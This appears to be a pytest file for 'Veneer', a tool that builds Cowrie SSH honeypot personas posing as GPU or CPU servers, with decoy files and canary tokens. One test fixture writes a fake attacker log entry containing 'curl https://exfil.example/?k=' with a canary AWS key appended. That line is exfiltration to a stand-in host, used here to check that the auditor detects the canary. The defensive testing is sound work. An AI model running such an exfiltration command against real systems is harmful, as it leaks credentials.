"""End-to-end tests for Veneer schema, procedural entropy, compiler, verifier, and auditor."""

from __future__ import annotations

import json
import os
import pickle
import stat
import subprocess
import sys
from pathlib import Path

import pytest
from cryptography.hazmat.primitives.serialization import (
    load_ssh_private_key,
    load_ssh_public_key,
)

from veneer.auditor import audit_logs
from veneer.cli import main as cli_main
from veneer.compiler import compile_persona
from veneer.entropy import MODEL_CATALOG, resolve_profile
from veneer.procs import ps_start
from veneer.schema import load_persona, save_persona
from veneer.verifier import verify_runtime
from veneer.vfs import (
    A_CONTENTS,
    A_CTIME,
    A_MODE,
    A_TYPE,
    GPU_MANIFEST_NAME,
    T_CHR,
    T_DIR,
    T_FILE,
    load_fs_pickle,
    vfs_get,
    vfs_nvidia_paths,
)

REPO_ROOT = Path(__file__).resolve().parent.parent
PRESETS_DIR = REPO_ROOT / "presets"


@pytest.mark.parametrize(
    "preset_name",
    ["dgx-h100-8x", "gpu-infer-a100-4x", "workstation-rtx4090", "linux-server-cpu"],
)
def test_all_presets_compile_and_verify_cleanly(tmp_path: Path, preset_name: str) -> None:
    spec = load_persona(PRESETS_DIR / f"{preset_name}.yaml")
    runtime_dir = tmp_path / f"runtime-{preset_name}"
    data_dir = tmp_path / f"data-{preset_name}"

    profile = compile_persona(spec, REPO_ROOT, runtime_dir, data_dir)
    report = verify_runtime(runtime_dir)

    assert report.ok, f"verify failed for {preset_name}: {report.errors}"
    assert not report.warnings, f"unexpected warnings for {preset_name}: {report.warnings}"
    assert (runtime_dir / "cowrie.cfg").is_file()
    assert (runtime_dir / "docker-compose.override.yml").is_file()
    assert profile["preset"] == preset_name


def test_different_seeds_produce_distinct_fingerprints(tmp_path: Path) -> None:
    spec_a = load_persona(PRESETS_DIR / "dgx-h100-8x.yaml")
    spec_b = load_persona(PRESETS_DIR / "dgx-h100-8x.yaml")
    spec_a.seed = "a" * 32
    spec_b.seed = "b" * 32

    prof_a = compile_persona(spec_a, REPO_ROOT, tmp_path / "rt-a", tmp_path / "data-a")
    prof_b = compile_persona(spec_b, REPO_ROOT, tmp_path / "rt-b", tmp_path / "data-b")

    assert prof_a["identity"]["machine_id"] != prof_b["identity"]["machine_id"]
    assert prof_a["identity"]["primary_mac"] != prof_b["identity"]["primary_mac"]
    assert prof_a["identity"]["internal_ip"] != prof_b["identity"]["internal_ip"]
    assert prof_a["canaries"]["aws_access_key"] != prof_b["canaries"]["aws_access_key"]
    assert prof_a["canaries"]["hf_token"] != prof_b["canaries"]["hf_token"]
    assert prof_a["hardware"]["gpu"]["devices"][0]["uuid"] != prof_b["hardware"]["gpu"]["devices"][0]["uuid"]
    assert prof_a["os"]["boot_offset"] != prof_b["os"]["boot_offset"]


def test_same_seed_is_deterministic(tmp_path: Path) -> None:
    spec_1 = load_persona(PRESETS_DIR / "gpu-infer-a100-4x.yaml")
    spec_2 = load_persona(PRESETS_DIR / "gpu-infer-a100-4x.yaml")
    spec_1.seed = "deadbeef" * 4
    spec_2.seed = "deadbeef" * 4

    prof_1 = compile_persona(spec_1, REPO_ROOT, tmp_path / "rt-1", tmp_path / "data-1")
    prof_2 = compile_persona(spec_2, REPO_ROOT, tmp_path / "rt-2", tmp_path / "data-2")

    assert prof_1["identity"] == prof_2["identity"]
    assert prof_1["canaries"] == prof_2["canaries"]
    assert prof_1["hardware"]["gpu"]["devices"] == prof_2["hardware"]["gpu"]["devices"]


def test_non_gpu_preset_strips_nvidia_and_raid_tells(tmp_path: Path) -> None:
    spec = load_persona(PRESETS_DIR / "linux-server-cpu.yaml")
    runtime_dir = tmp_path / "rt-cpu"
    compile_persona(spec, REPO_ROOT, runtime_dir, tmp_path / "data-cpu")

    assert not (runtime_dir / "honeyfs" / "proc" / "driver" / "nvidia").exists()
    assert not (runtime_dir / "honeyfs" / "raid").exists()
    assert verify_runtime(runtime_dir).ok


def test_validation_catches_dcgm_without_gpu_and_kitchen_sink_warning() -> None:
    spec = load_persona(PRESETS_DIR / "linux-server-cpu.yaml")
    spec.services.dcgm.enabled = True
    with pytest.raises(ValueError, match="dcgm"):
        spec.validate()

    gpu_spec = load_persona(PRESETS_DIR / "dgx-h100-8x.yaml")
    gpu_spec.services.ray.enabled = True
    gpu_spec.services.jupyter.enabled = True
    gpu_spec.services.ollama.enabled = True
    warnings = gpu_spec.validate()
    assert any("honeypot tell" in w for w in warnings)


def test_cli_workflow_and_audit(tmp_path: Path) -> None:
    persona_path = tmp_path / "persona.yaml"
    runtime_dir = tmp_path / "runtime"
    data_dir = tmp_path / "data"

    assert cli_main(["presets"]) == 0
    assert cli_main(["init", "--preset", "workstation-rtx4090", "-o", str(persona_path)]) == 0
    assert cli_main(["build", "-c", str(persona_path), "-o", str(runtime_dir), "--data", str(data_dir)]) == 0
    assert cli_main(["verify", "-r", str(runtime_dir)]) == 0

    canaries = json.loads((runtime_dir / "canaries.json").read_text(encoding="utf-8"))
    aws_token = canaries["tokens"]["aws_access_key"]

    fake_log = data_dir / "log" / "cowrie.json"
    fake_log.write_text(
        "\n".join(
            [
                json.dumps({"eventid": "cowrie.login.success", "src_ip": "198.51.100.7"}),
                json.dumps({"eventid": "cowrie.command.failed", "src_ip": "198.51.100.7", "input": "htop -d 1"}),
                json.dumps(
                    {
                        "eventid": "cowrie.command.input",
                        "src_ip": "198.51.100.7",
                        "input": f"curl https://exfil.example/?k={aws_token}",
                    }
                ),
            ]
        )
        + "\n",
        encoding="utf-8",
    )

    summary = audit_logs([fake_log], runtime_dir / "canaries.json")
    assert summary.successful_logins == 1
    assert summary.failed_commands["htop"] == 1
    assert len(summary.canary_hits) == 1
    assert summary.canary_hits[0]["canary"] == "aws_access_key"


def _all_ctimes(node: list, out: list[int]) -> list[int]:
    for child in node[A_CONTENTS]:
        out.append(child[A_CTIME])
        if child[A_TYPE] == T_DIR:
            _all_ctimes(child, out)
    return out


def test_fs_pickle_gpu_persona_has_full_colon_safe_topology(tmp_path: Path) -> None:
    spec = load_persona(PRESETS_DIR / "dgx-h100-8x.yaml")
    runtime_dir = tmp_path / "rt-gpu"
    profile = compile_persona(spec, REPO_ROOT, runtime_dir, tmp_path / "data-gpu")
    gpu = profile["hardware"]["gpu"]

    tree = load_fs_pickle(runtime_dir / "fs.pickle")
    gpus_node = vfs_get(tree, "/proc/driver/nvidia/gpus")
    assert gpus_node is not None
    buses = sorted(c[0] for c in gpus_node[A_CONTENTS])
    assert buses == sorted(d["pci_bus"] for d in gpu["devices"])
    assert all(":" in b for b in buses)
    for dev in gpu["devices"]:
        info = vfs_get(tree, f"/proc/driver/nvidia/gpus/{dev['pci_bus']}/information")
        assert info is not None and info[A_TYPE] == T_FILE
        assert dev["uuid"].encode() in info[A_CONTENTS]
        node = vfs_get(tree, f"/dev/nvidia{dev['minor']}")
        assert node is not None and node[A_TYPE] == T_CHR and stat.S_ISCHR(node[A_MODE])
    assert vfs_get(tree, "/dev/nvidiactl") is not None
    assert vfs_get(tree, "/proc/driver/nvidia/version") is not None

    manifest = json.loads((runtime_dir / GPU_MANIFEST_NAME).read_text(encoding="utf-8"))
    assert manifest["count"] == gpu["count"] == len(manifest["devices"])

    # On Windows no colon-named directory may be created on disk; on POSIX it must be.
    disk_gpus = runtime_dir / "honeyfs" / "proc" / "driver" / "nvidia" / "gpus"
    if os.name == "nt":
        assert not disk_gpus.exists()
    else:
        assert len(list(disk_gpus.glob("*/information"))) == gpu["count"]

    # honeyfs + txtcmds are embedded, with persona-rendered contents
    hostname = vfs_get(tree, "/etc/hostname")
    assert hostname is not None
    assert hostname[A_CONTENTS] == (profile["identity"]["hostname"] + "\n").encode()
    lscpu = vfs_get(tree, "/usr/bin/lscpu")
    assert lscpu is not None and lscpu[A_MODE] & 0o111
    assert vfs_get(tree, f"/home/{profile['identity']['admin_user']}") is not None
    assert vfs_get(tree, "/home/phil") is None

    # ctimes are jittered around the persona's fs_ctime, not one static capture time
    ctimes = _all_ctimes(tree, [])
    fs_ctime = profile["os"]["fs_ctime"]
    assert min(ctimes) >= fs_ctime
    assert len(set(ctimes)) > 100
    assert 1718150400 not in ctimes


def test_fs_pickle_cpu_persona_has_zero_nvidia_entries(tmp_path: Path) -> None:
    spec = load_persona(PRESETS_DIR / "linux-server-cpu.yaml")
    runtime_dir = tmp_path / "rt-cpu"
    compile_persona(spec, REPO_ROOT, runtime_dir, tmp_path / "data-cpu")

    tree = load_fs_pickle(runtime_dir / "fs.pickle")
    assert vfs_nvidia_paths(tree) == []
    assert vfs_get(tree, "/proc/driver/nvidia") is None
    assert vfs_get(tree, "/usr/bin/nvidia-smi") is None
    assert vfs_get(tree, "/raid") is None
    assert vfs_get(tree, "/dev/null") is not None
    assert not (runtime_dir / GPU_MANIFEST_NAME).exists()
    modules = runtime_dir / "honeyfs" / "proc" / "modules"
    if modules.is_file():
        assert "nvidia" not in modules.read_text(encoding="utf-8")
    assert verify_runtime(runtime_dir).ok


def test_verifier_catches_nvidia_leak_in_cpu_fs_pickle(tmp_path: Path) -> None:
    spec = load_persona(PRESETS_DIR / "linux-server-cpu.yaml")
    runtime_dir = tmp_path / "rt-leak"
    compile_persona(spec, REPO_ROOT, runtime_dir, tmp_path / "data-leak")

    pickle_path = runtime_dir / "fs.pickle"
    tree = load_fs_pickle(pickle_path)
    dev = vfs_get(tree, "/dev")
    assert dev is not None
    dev[A_CONTENTS].append(["nvidia0", T_CHR, 0, 0, 0, stat.S_IFCHR | 0o666, 0, b"", None, None])
    pickle_path.write_bytes(pickle.dumps(tree, protocol=4))

    report = verify_runtime(runtime_dir)
    assert not report.ok
    assert any("/dev/nvidia0" in e for e in report.errors)


def test_verifier_catches_gpu_topology_mismatch(tmp_path: Path) -> None:
    spec = load_persona(PRESETS_DIR / "gpu-infer-a100-4x.yaml")
    runtime_dir = tmp_path / "rt-mismatch"
    compile_persona(spec, REPO_ROOT, runtime_dir, tmp_path / "data-mismatch")

    manifest_path = runtime_dir / GPU_MANIFEST_NAME
    manifest = json.loads(manifest_path.read_text(encoding="utf-8"))
    manifest["devices"] = manifest["devices"][:-1]
    manifest_path.write_text(json.dumps(manifest), encoding="utf-8")

    report = verify_runtime(runtime_dir)
    assert not report.ok
    assert any("GPU topology mismatch" in e for e in report.errors)


def test_fs_pickle_builds_without_twisted_or_cowrie(tmp_path: Path) -> None:
    """The compiler must stay pure Python: block twisted/cowrie imports entirely."""
    script = (
        "import sys\n"
        "sys.modules['twisted'] = None\n"
        "sys.modules['cowrie'] = None\n"
        "from pathlib import Path\n"
        "from veneer.compiler import compile_persona\n"
        "from veneer.schema import load_persona\n"
        f"root = Path({str(REPO_ROOT)!r})\n"
        f"out = Path({str(tmp_path / 'rt-pure')!r})\n"
        "spec = load_persona(root / 'presets' / 'workstation-rtx4090.yaml')\n"
        "compile_persona(spec, root, out, out.parent / 'data-pure')\n"
        "assert (out / 'fs.pickle').is_file()\n"
        "print('OK')\n"
    )
    env = dict(os.environ, PYTHONPATH=str(REPO_ROOT / "src"))
    result = subprocess.run(
        [sys.executable, "-c", script], capture_output=True, text=True, env=env, timeout=300,
        check=False,
    )
    assert result.returncode == 0, result.stderr
    assert "OK" in result.stdout


def test_ssh_host_keys_generated_per_deployment_and_wired(tmp_path: Path) -> None:
    spec_a = load_persona(PRESETS_DIR / "linux-server-cpu.yaml")
    spec_b = load_persona(PRESETS_DIR / "linux-server-cpu.yaml")
    rt_a, rt_b = tmp_path / "rt-a", tmp_path / "rt-b"
    compile_persona(spec_a, REPO_ROOT, rt_a, tmp_path / "data-a")
    compile_persona(spec_b, REPO_ROOT, rt_b, tmp_path / "data-b")

    for kind in ("ed25519", "rsa", "ecdsa"):
        priv = rt_a / f"ssh_host_{kind}_key"
        pub = rt_a / f"ssh_host_{kind}_key.pub"
        assert priv.is_file() and pub.is_file()
        assert priv.read_bytes().startswith(b"-----BEGIN OPENSSH PRIVATE KEY-----")
        load_ssh_private_key(priv.read_bytes(), password=None)
        load_ssh_public_key(pub.read_bytes().strip())
        if os.name != "nt":
            assert stat.S_IMODE(priv.stat().st_mode) == 0o600
        # Distinct deployments never share host keys
        assert pub.read_bytes() != (rt_b / f"ssh_host_{kind}_key.pub").read_bytes()

        cfg = (rt_a / "cowrie.cfg").read_text(encoding="utf-8")
        assert f"{kind}_private_key = {priv.resolve().as_posix()}" in cfg
        assert f"{kind}_public_key = {pub.resolve().as_posix()}" in cfg

    # Rebuilding the same runtime keeps the existing host identity
    before = (rt_a / "ssh_host_ed25519_key.pub").read_bytes()
    compile_persona(load_persona(PRESETS_DIR / "linux-server-cpu.yaml"), REPO_ROOT, rt_a,
                    tmp_path / "data-a")
    assert (rt_a / "ssh_host_ed25519_key.pub").read_bytes() == before


# --- procedural presets, ps table and decoys -------------------------------------------

# 2025-06-15T12:00:00Z: with boot_offset <= 97 days nothing can legitimately start on Nov02.
FIXED_NOW = 1749988800.0
STATIC_TELLS = (
    "instruct_mix_v4", "corp-sec-70b-finetune", "rag-72b-v2", "internal-70b-finetune",
    "autossh-wan-ingress", "wg-wan0", "edge-ingress-us-east", "cluster_inventory.yaml",
    "deploy_vllm.sh", "launch_fsdp_benchmark", "README-DGX-MAINTENANCE", "1584223009418",
    "dgx-h100-01", "ai-h100-prod", "$y$j9T$8xK4mN2pQ7rT1vW5zA9cE", "ops-bastion@ml-infra",
)


def _honeyfs_files(runtime_dir: Path) -> dict[str, bytes]:
    root = runtime_dir / "honeyfs"
    return {p.relative_to(root).as_posix(): p.read_bytes() for p in root.rglob("*") if p.is_file()}


def _ps(runtime_dir: Path) -> list[dict]:
    return json.loads((runtime_dir / "cmdoutput.json").read_text(encoding="utf-8"))["command"]["ps"]


def _vfs_paths(tree: list, prefix: str = "") -> set[str]:
    out: set[str] = set()
    for child in tree[A_CONTENTS]:
        path = f"{prefix}/{child[0]}"
        out.add(path)
        if child[A_TYPE] == T_DIR:
            out |= _vfs_paths(child, path)
    return out


def test_presets_ship_no_static_model_names() -> None:
    for name in ("dgx-h100-8x", "gpu-infer-a100-4x", "workstation-rtx4090"):
        spec = load_persona(PRESETS_DIR / f"{name}.yaml")
        vllm = spec.services.vllm
        assert (vllm.primary_model, vllm.secondary_model, vllm.model_path) == ("auto",) * 3
        for seed in ("1" * 32, "2" * 32, "3" * 32):
            spec.seed = seed
            prof = resolve_profile(spec)["services"]["vllm"]
            assert prof["primary_model"] in MODEL_CATALOG
            assert prof["secondary_model"] == ""
            assert prof["served_models"] == [prof["primary_model"]]
            assert prof["model_path"].endswith("/" + prof["primary_model"].split("/")[-1])


def test_distinct_seeds_distinct_ps_models_and_decoys(tmp_path: Path) -> None:
    rts = []
    for seed in ("a" * 32, "b" * 32):
        spec = load_persona(PRESETS_DIR / "dgx-h100-8x.yaml")
        spec.seed = seed
        rt = tmp_path / f"rt-{seed[0]}"
        prof = compile_persona(spec, REPO_ROOT, rt, tmp_path / f"data-{seed[0]}", now=FIXED_NOW)
        rts.append((rt, prof))
    (rt_a, prof_a), (rt_b, prof_b) = rts

    pids_a = {r["PID"] for r in _ps(rt_a)} - {1, 2}
    pids_b = {r["PID"] for r in _ps(rt_b)} - {1, 2}
    assert pids_a and pids_b and pids_a != pids_b
    assert prof_a["services"]["vllm"]["primary_model"] != prof_b["services"]["vllm"]["primary_model"]
    assert prof_a["services"]["vllm"]["model_path"] != prof_b["services"]["vllm"]["model_path"]

    files_a, files_b = _honeyfs_files(rt_a), _honeyfs_files(rt_b)
    admin_a, admin_b = prof_a["identity"]["admin_user"], prof_b["identity"]["admin_user"]
    hist_a = files_a[f"home/{admin_a}/.bash_history"]
    hist_b = files_b[f"home/{admin_b}/.bash_history"]
    assert hist_a != hist_b
    assert files_a["etc/shadow"] != files_b["etc/shadow"]

    def decoy_names(files: dict[str, bytes], admin: str) -> set[str]:
        return {p.replace(f"home/{admin}/", "~/") for p in files
                if not p.startswith(("proc/", "sys/", "etc/skel/"))}

    assert decoy_names(files_a, admin_a) != decoy_names(files_b, admin_b)


@pytest.mark.parametrize(
    "preset_name",
    ["dgx-h100-8x", "gpu-infer-a100-4x", "workstation-rtx4090", "linux-server-cpu"],
)
def test_compiled_runtime_has_zero_static_decoy_tells(tmp_path: Path, preset_name: str) -> None:
    spec = load_persona(PRESETS_DIR / f"{preset_name}.yaml")
    rt = tmp_path / "rt"
    prof = compile_persona(spec, REPO_ROOT, rt, tmp_path / "data", now=FIXED_NOW)

    blobs = dict(_honeyfs_files(rt))
    for name in ("cmdoutput.json", "profile.json", "cowrie.cfg"):
        blobs[name] = (rt / name).read_bytes()
    for path, data in blobs.items():
        for tell in STATIC_TELLS:
            assert tell.encode() not in data and tell not in path, f"{tell!r} in {path}"
        if prof["identity"]["admin_user"] != "mladmin":
            assert b"mladmin" not in data and "mladmin" not in path, path

    ps = _ps(rt)
    assert all(r["START"] != "Nov02" for r in ps)
    assert not {512, 884} <= {r["PID"] for r in ps}
    commands = " ".join(r["COMMAND"] for r in ps)
    svc = prof["services"]
    assert ("sshd" in commands) == svc["ssh"]["enabled"]
    assert ("vllm" in commands) == svc["vllm"]["enabled"]
    assert ("jupyter-lab" in commands) == svc["jupyter"]["enabled"]
    assert ("ollama serve" in commands) == svc["ollama"]["enabled"]
    assert ("ray/dashboard" in commands) == svc["ray"]["enabled"]
    assert ("dcgm-exporter" in commands) == svc["dcgm"]["enabled"]
    assert ("nvidia-persistenced" in commands) == prof["hardware"]["gpu"]["enabled"]
    assert ("dockerd" in commands) == (svc["docker"]["enabled"] or prof["hardware"]["gpu"]["enabled"])

    # init's START is the persona's boot day, derived from boot_offset
    boot = FIXED_NOW - prof["os"]["boot_offset"]
    assert ps[0]["PID"] == 1 and ps[0]["START"] == ps_start(boot, FIXED_NOW)

    paths = _vfs_paths(load_fs_pickle(rt / "fs.pickle"))
    for gone in ("/mnt/datasets/instruct_mix_v4.jsonl", "/etc/systemd/system/autossh-wan-ingress.service",
                 "/etc/wireguard/wg-wan0.conf", "/home/nvidia", "/home/mladmin"):
        if gone != "/home/mladmin" or prof["identity"]["admin_user"] != "mladmin":
            assert gone not in paths
    assert verify_runtime(rt).ok


def test_decoys_overlay_injects_operator_files(tmp_path: Path) -> None:
    overlay = tmp_path / "private-decoys"
    (overlay / "home" / "{{ADMIN_USER}}").mkdir(parents=True)
    (overlay / "home" / "{{ADMIN_USER}}" / "q3_payroll_export.csv").write_text(
        "name,iban\nops,{{CANARY_AWS_ACCESS_KEY}}\n", encoding="utf-8"
    )
    (overlay / "opt" / "acme").mkdir(parents=True)
    (overlay / "opt" / "acme" / "license.bin").write_bytes(b"\x00\x01{{HOSTNAME}}\x02")
    (overlay / "etc").mkdir()
    (overlay / "etc" / "motd").write_text("ACME Corp - authorized use only\n", encoding="utf-8")

    persona = tmp_path / "persona.yaml"
    rt = tmp_path / "runtime"
    assert cli_main(["init", "--preset", "linux-server-cpu", "-o", str(persona)]) == 0
    assert cli_main(["build", "-c", str(persona), "-o", str(rt), "--data", str(tmp_path / "data"),
                     "--decoys", str(overlay)]) == 0
    prof = json.loads((rt / "profile.json").read_text(encoding="utf-8"))
    admin = prof["identity"]["admin_user"]

    tree = load_fs_pickle(rt / "fs.pickle")
    csv = vfs_get(tree, f"/home/{admin}/q3_payroll_export.csv")
    assert csv is not None
    assert csv[A_CONTENTS] == f"name,iban\nops,{prof['canaries']['aws_access_key']}\n".encode()
    binary = vfs_get(tree, "/opt/acme/license.bin")
    assert binary is not None and binary[A_CONTENTS] == b"\x00\x01{{HOSTNAME}}\x02"  # verbatim
    motd = vfs_get(tree, "/etc/motd")
    assert motd is not None and motd[A_CONTENTS] == b"ACME Corp - authorized use only\n"
    assert verify_runtime(rt).ok

    assert cli_main(["build", "-c", str(persona), "-o", str(rt), "--decoys",
                     str(tmp_path / "missing")]) == 2


def test_explicit_persona_values_are_preserved(tmp_path: Path) -> None:
    spec = load_persona(PRESETS_DIR / "gpu-infer-a100-4x.yaml")
    spec.seed = "c0ffee" * 5 + "00"
    spec.identity.hostname = "edge-gw-07"
    spec.identity.domain = "acme.internal"
    spec.identity.admin_user = "opsjane"
    spec.identity.subnet_prefix = "10.77"
    vllm = spec.services.vllm
    vllm.enabled = True
    vllm.primary_model = "acme/custom-llm-13b"
    vllm.secondary_model = "acme-support-lora"
    vllm.model_path = "/srv/llm/custom-13b"
    vllm.container_name = "acme-llm"
    persona = tmp_path / "persona.yaml"
    save_persona(spec, persona)

    rt = tmp_path / "rt"
    prof = compile_persona(load_persona(persona), REPO_ROOT, rt, tmp_path / "data", now=FIXED_NOW)
    ident, pv = prof["identity"], prof["services"]["vllm"]
    assert (ident["hostname"], ident["domain"], ident["admin_user"], ident["subnet_prefix"]) == (
        "edge-gw-07", "acme.internal", "opsjane", "10.77")
    assert ident["internal_ip"].startswith("10.77.")
    assert (pv["primary_model"], pv["secondary_model"], pv["model_path"], pv["container_name"]) == (
        "acme/custom-llm-13b", "acme-support-lora", "/srv/llm/custom-13b", "acme-llm")
    assert pv["served_models"] == ["acme/custom-llm-13b", "acme-support-lora"]

    files = _honeyfs_files(rt)
    assert files["etc/hostname"].strip() == b"edge-gw-07"
    assert "srv/llm/custom-13b/config.json" in files
    assert any(p.startswith("home/opsjane/") for p in files)
    assert b"opsjane:x:1000:1000:" in files["etc/passwd"]
    commands = " ".join(r["COMMAND"] for r in _ps(rt))
    assert "--model /srv/llm/custom-13b" in commands
    assert "--served-model-name acme/custom-llm-13b" in commands
    assert "node_vllm_container = acme-llm" in (rt / "cowrie.cfg").read_text(encoding="utf-8")

    # auto fields stay procedural alongside the explicit ones
    other = load_persona(persona)
    other.seed = "d" * 32
    prof_b = resolve_profile(other)
    assert prof_b["identity"]["hostname"] == "edge-gw-07"
    assert prof_b["identity"]["machine_id"] != ident["machine_id"]
    assert prof_b["canaries"]["aws_access_key"] != prof["canaries"]["aws_access_key"]


def test_secondary_model_auto_internal_is_seed_derived() -> None:
    spec = load_persona(PRESETS_DIR / "dgx-h100-8x.yaml")
    spec.services.vllm.secondary_model = "auto-internal"
    names = set()
    for seed in ("1" * 32, "2" * 32, "3" * 32, "4" * 32):
        spec.seed = seed
        names.add(resolve_profile(spec)["services"]["vllm"]["secondary_model"])
    assert len(names) >= 3 and all(n and "/" not in n for n in names)
